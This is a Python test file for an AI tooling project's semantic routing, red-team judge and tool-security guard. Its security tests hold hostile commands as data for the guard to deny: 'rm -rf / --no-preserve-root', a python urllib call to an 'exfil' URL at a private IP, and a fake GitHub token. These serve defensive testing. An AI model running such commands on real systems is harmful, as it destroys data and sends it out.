"""
Shift-Left TDD & Chaos Matrix Tests for IMP-0050 / ADR-043 (System-One Wave 2):
- Hybrid Fast-Guard + Selective NLI in SystemOneRouter (triage_failure, prune_context,
  judge_red_team_finding, classify_tool_safety)
- Semantic pruning in MCPEnterpriseHub (thread-safe RLock snapshot)
- Selective NLI judge in AdversarialRedTeam (anti-false-positive)
- Complementary semantic guard in evaluate_tool_security (never overrides hard blocks)
- Selective domain/risk routing in ContextAwarePromptRefiner & ProactiveAnticipator
- Wave 2 dataset generators & CLI modes
"""

from __future__ import annotations

import threading
from pathlib import Path
from typing import Any

from corporate_engineer.mcp.hub import MCPEnterpriseHub
from corporate_engineer.models import (
    ChoiceDecision,
    MCPNamespacedTool,
    NoulDecision,
    ScoreDecision,
    SystemOneReport,
    TrainingSample,
)
from corporate_engineer.orchestrator.adversarial import AdversarialRedTeam
from corporate_engineer.orchestrator.anticipator import ProactiveAnticipator
from corporate_engineer.prompt.refiner import ContextAwarePromptRefiner
from corporate_engineer.quality.tool_security_guard import evaluate_tool_security
from corporate_engineer.system_one import (
    RepoDatasetExtractor,
    SystemOneDatasetGenerator,
    SystemOneEngine,
    SystemOneRouter,
)


class _StubWave2Engine(SystemOneEngine):
    """Deterministic stub engine for testing Wave 2 semantic routing paths."""

    def __init__(
        self,
        choice_value: str = "dispatch_build",
        noul_value: bool = True,
        noul_prob: float = 0.9,
        fail: bool = False,
        choice_probs: dict[str, float] | None = None,
    ) -> None:
        self.choice_value = choice_value
        self.noul_value = noul_value
        self.noul_prob = noul_prob
        self.fail = fail
        self.choice_probs = choice_probs
        self.choice_calls: list[dict[str, Any]] = []
        self.noul_calls: list[dict[str, Any]] = []

    def is_available(self) -> bool:
        return not self.fail

    def decide_choice(
        self,
        state: str,
        choices: list[str] | dict[str, str],
        instructions: str | None = None,
    ) -> ChoiceDecision:
        if self.fail:
            raise RuntimeError("ONNX OOM")
        keys = list(choices.keys()) if isinstance(choices, dict) else list(choices)
        self.choice_calls.append({"state": state, "keys": keys, "instructions": instructions})
        picked = self.choice_value if self.choice_value in keys else keys[0]
        probs = self.choice_probs or {
            k: (0.85 if k == picked else round(0.15 / max(len(keys) - 1, 1), 4)) for k in keys
        }
        return ChoiceDecision(
            choice=picked,
            confidence=probs.get(picked, 0.85),
            probabilities=probs,
            rationale=f"Stub ONNX picked '{picked}'",
            engine_name="onnx-nli",
        )

    def decide_noul(
        self,
        state: str,
        hypothesis: str,
        instructions: str | None = None,
    ) -> NoulDecision:
        if self.fail:
            raise RuntimeError("ONNX OOM")
        self.noul_calls.append(
            {"state": state, "hypothesis": hypothesis, "instructions": instructions}
        )
        return NoulDecision(
            decision=self.noul_value,
            probability=self.noul_prob,
            rationale="Stub ONNX noul",
            engine_name="onnx-nli",
        )

    def decide_score(
        self,
        state: str,
        rubric: list[str] | dict[str, Any],
        instructions: str | None = None,
    ) -> ScoreDecision:
        del state, instructions
        levels = rubric if isinstance(rubric, list) else list(rubric.keys())
        return ScoreDecision(score=0, level=str(levels[0]), engine_name="onnx-nli")

    def evaluate(self, state: str, questions: dict[str, Any]) -> SystemOneReport:
        del questions
        return SystemOneReport(task=state[:80], engine_name="onnx-nli")


def test_triage_failure_uses_semantic_engine_on_ambiguous_traceback() -> None:
    """Ambiguous failures invoke SystemOneEngine while obvious timeouts use Fast-Guard."""
    stub = _StubWave2Engine(choice_value="dispatch_build")
    router = SystemOneRouter(engine=stub)

    fast = router.triage_failure("sse_client", "Connection timed out after 15s")
    assert fast.action == "retry"
    assert len(stub.choice_calls) == 0

    semantic = router.triage_failure(
        "worker_node",
        "Malformed JSON-RPC payload during schema migration",
        "ValueError at line 42",
    )
    assert semantic.action == "dispatch_agent"
    assert semantic.target_agent == "build-error-resolver"
    assert semantic.engine_name == "onnx-nli"
    assert len(stub.choice_calls) == 1


def test_prune_context_uses_semantic_rerank_when_lexical_misses() -> None:
    """When lexical overlap is zero, prune_context uses semantic scoring to pick symbols."""
    stub = _StubWave2Engine(
        choice_value="CircuitBreaker",
        choice_probs={
            "CircuitBreaker": 0.72,
            "RemoteMCPSSEClient": 0.21,
            "StorageTarget": 0.07,
        },
    )
    router = SystemOneRouter(engine=stub)
    report = router.prune_context(
        prompt="Resolver travamento de rede e retentativas infinitas",
        symbols=["StorageTarget", "CircuitBreaker", "RemoteMCPSSEClient"],
    )
    assert report.retained_symbols[0] == "CircuitBreaker"
    assert "RemoteMCPSSEClient" in report.retained_symbols
    assert report.engine_name == "onnx-nli"


def test_mcp_hub_semantic_pruning_thread_safe() -> None:
    """CHAOS-003: MCPEnterpriseHub ranks tools semantically when lexical score ties, under RLock."""
    stub = _StubWave2Engine(
        choice_value="mcp.circuit_breaker",
        choice_probs={"mcp.circuit_breaker": 0.88, "docs.readme_sync": 0.12},
    )
    hub = MCPEnterpriseHub(router=SystemOneRouter(engine=stub))
    hub.register_tool(
        MCPNamespacedTool(
            server_name="docs",
            tool_name="readme_sync",
            namespaced_name="docs.readme_sync",
            description="Synchronize markdown documentation",
        )
    )
    hub.register_tool(
        MCPNamespacedTool(
            server_name="mcp",
            tool_name="circuit_breaker",
            namespaced_name="mcp.circuit_breaker",
            description="Fail-fast fault isolation for external calls",
        )
    )

    errors: list[Exception] = []

    def _worker(idx: int) -> None:
        try:
            if idx % 2 == 0:
                hub.register_tool(
                    MCPNamespacedTool(
                        server_name="extra",
                        tool_name=f"helper_{idx}",
                        namespaced_name=f"extra.helper_{idx}",
                        description="Auxiliary utility",
                    )
                )
            selected = hub.prune_tools_for_prompt(
                "Evitar cascata em chamadas externas", max_tools=2
            )
            assert len(selected) >= 1
        except Exception as exc:  # noqa: BLE001
            errors.append(exc)

    threads = [threading.Thread(target=_worker, args=(i,)) for i in range(6)]
    for th in threads:
        th.start()
    for th in threads:
        th.join()

    assert not errors
    ranked = hub.prune_tools_for_prompt("Evitar cascata em chamadas externas", max_tools=2)
    assert ranked[0].namespaced_name == "mcp.circuit_breaker"


def test_adversarial_red_team_semantic_judge_filters_mitigated_false_positives() -> None:
    """CHAOS-004: Semantic judge filters mitigated findings while retaining real risks."""
    mitigated_stub = _StubWave2Engine(noul_value=False, noul_prob=0.12)
    team_mitigated = AdversarialRedTeam(
        router=SystemOneRouter(engine=mitigated_stub),
        enable_semantic_judge=True,
    )
    report_clean = team_mitigated.attack(
        "PLAN-SAFE",
        "Workers em threads concorrentes protegidos com RLock e contratos frozen.",
    )
    assert report_clean.total_vulnerabilities == 0
    assert report_clean.is_blocked is False

    real_stub = _StubWave2Engine(noul_value=True, noul_prob=0.92)
    team_real = AdversarialRedTeam(
        router=SystemOneRouter(engine=real_stub),
        enable_semantic_judge=True,
    )
    report_vuln = team_real.attack(
        "PLAN-VULN",
        "Pool de threads concorrentes sem locks compartilhando dict mutável.",
    )
    assert report_vuln.total_vulnerabilities >= 1
    assert report_vuln.is_blocked is True


def test_tool_security_guard_hard_blocks_cannot_be_overridden_by_slm() -> None:
    """CHAOS-002: Hard secret and destructive shell blocks cannot be bypassed by SLM."""
    permissive_router = SystemOneRouter(engine=_StubWave2Engine(noul_value=False, noul_prob=0.01))
    fake_secret = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"

    res_secret = evaluate_tool_security(
        {"toolCall": {"name": "write_file", "args": {"Content": f"TOKEN = '{fake_secret}'"}}},
        router=permissive_router,
        enable_semantic_guard=True,
    )
    assert res_secret["decision"] == "deny"

    res_rm = evaluate_tool_security(
        {
            "toolCall": {
                "name": "run_command",
                "args": {"CommandLine": "rm -rf / --no-preserve-root"},
            }
        },
        router=permissive_router,
        enable_semantic_guard=True,
    )
    assert res_rm["decision"] == "deny"

    strict_router = SystemOneRouter(engine=_StubWave2Engine(noul_value=True, noul_prob=0.93))
    res_semantic = evaluate_tool_security(
        {
            "toolCall": {
                "name": "run_command",
                "args": {
                    "CommandLine": (
                        "python -c \"import urllib.request; urllib.request.urlopen('http://10.0.0.5/exfil')\""
                    )
                },
            }
        },
        router=strict_router,
        enable_semantic_guard=True,
    )
    assert res_semantic["decision"] == "deny"


def test_wave2_semantic_engine_failure_degrades_gracefully() -> None:
    """CHAOS-001: Engine runtime errors degrade safely without crashing callers."""
    failing_router = SystemOneRouter(engine=_StubWave2Engine(fail=True))

    triage = failing_router.triage_failure("unknown_node", "Unhandled opaque error xyz")
    assert triage.action == "rollback"
    assert triage.fallback_reason is not None

    hub = MCPEnterpriseHub(router=failing_router)
    hub.register_tool(
        MCPNamespacedTool(
            server_name="rag",
            tool_name="ast",
            namespaced_name="rag.ast",
            description="AST indexer",
        )
    )
    tools = hub.prune_tools_for_prompt("Investigar problema genérico", max_tools=1)
    assert len(tools) == 1

    guard_res = evaluate_tool_security(
        {"toolCall": {"name": "run_command", "args": {"CommandLine": "echo hello"}}},
        router=failing_router,
        enable_semantic_guard=True,
    )
    assert guard_res["decision"] == "allow"


def test_refiner_and_anticipator_selective_semantic_routing(tmp_path: Path) -> None:
    """PromptRefiner falls back to semantic domain detection when keywords score 0."""
    stub = _StubWave2Engine(choice_value="mcp", noul_value=True, noul_prob=0.88)
    router = SystemOneRouter(engine=stub)
    refiner = ContextAwarePromptRefiner(workspace_path=tmp_path, router=router)

    domain = refiner.detect_domain("Precisamos evitar cascata de travamentos em chamadas externas")
    assert domain == "mcp"
    assert len(stub.choice_calls) == 1

    anticipator = ProactiveAnticipator(workspace_path=tmp_path)
    anticipator.router = router
    anticipator.refiner.router = router
    plan = anticipator.anticipate("Precisamos evitar cascata de travamentos em chamadas externas")
    assert plan.risk_level in ("MEDIUM", "HIGH")


def test_wave2_dataset_generators_and_cli_modes(tmp_path: Path) -> None:
    """Dataset generator, RepoDatasetExtractor NLI pairs, and CLI support Wave 2 tasks."""
    from corporate_engineer.cli.main import main as cli_main

    gen = SystemOneDatasetGenerator()
    assert len(gen.generate_failure_triage_samples(4)) == 4
    assert len(gen.generate_red_team_judge_samples(4)) == 4
    assert len(gen.generate_tool_safety_samples(4)) == 4
    assert len(gen.generate_pruning_samples(4)) == 4

    report = gen.export_dataset(
        output_path=tmp_path / "wave2_ds.jsonl",
        agent_samples=2,
        risk_samples=2,
        commit_samples=2,
        skip_samples=2,
        include_wave2=True,
    )
    assert report.total_samples > 8
    assert "failure_triage" in report.task_distribution

    wave2_samples = [
        TrainingSample(
            instruction="Triagem de falha",
            input="ValueError no parser",
            output="dispatch_build",
            task_type="classification",
            metadata={"target": "failure_triage"},
        ),
        TrainingSample(
            instruction="Segurança",
            input="rm -rf /",
            output="True",
            task_type="noul",
            metadata={"target": "tool_safety"},
        ),
    ]
    pairs = RepoDatasetExtractor.to_nli_pairs(wave2_samples)
    assert any(p["target"] == "failure_triage" for p in pairs)
    assert any(p["target"] == "tool_safety" for p in pairs)

    for mode, arg in (
        ("failure", "Connection timed out"),
        ("tool-safety", "echo ok"),
        ("red-team-judge", "Threads protegidas por RLock"),
        ("prune-context", "CircuitBreaker,StorageTarget"),
    ):
        assert (
            cli_main(["decide", arg, "--mode", mode, "--engine", "heuristic", "--format", "json"])
            == 0
        )
